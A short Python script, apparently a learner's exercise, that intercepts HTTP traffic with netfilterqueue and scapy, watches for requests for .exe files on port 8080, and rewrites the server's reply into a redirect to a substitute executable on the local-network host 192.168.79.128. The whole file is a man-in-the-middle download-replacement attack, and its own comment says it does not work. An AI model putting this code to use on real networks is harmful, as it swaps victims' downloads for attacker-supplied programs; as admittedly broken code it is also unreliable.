#!/usr/bin/env python
import netfilterqueue
import scapy.all as scapy
# DOES NOT WORK, USE OTHER CODE
ack_list = []

def set_load(packet, load):
    packet[scapy.Raw].load = load
    del packet[scapy.IP].len
    del packet[scapy.IP].chksum
    del packet[scapy.TCP].chksum
    return packet

def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload()) # WHY CONVERT INTO SCAPY_PACKET?

    if scapy_packet.haslayer(scapy.TCP) and scapy_packet.haslayer(scapy.Raw):
        if scapy_packet[scapy.TCP].dport == 8080:
            if b".exe" in scapy_packet[scapy.Raw].load and b"192.168.79.128" not in scapy_packet[scapy.Raw].load:
                print("[+] exe Request")
                ack_list.append(scapy_packet[scapy.TCP].ack)


        elif scapy_packet[scapy.TCP].sport == 8080:
            if scapy_packet[scapy.TCP].seq in ack_list:
                ack_list.remove(scapy_packet[scapy.TCP].seq)
                print("[+] Replacing file")
                modified_packet = set_load(scapy_packet, "HTTP/1.1 301 Moved Permanently\nLocation: https://192.168.79.128/Files/winzip76(test_file).exe\n\n")

                packet.set_payload(bytes(modified_packet))

    packet.accept()


queue = netfilterqueue.NetfilterQueue()
queue.bind(0, process_packet)
queue.run()
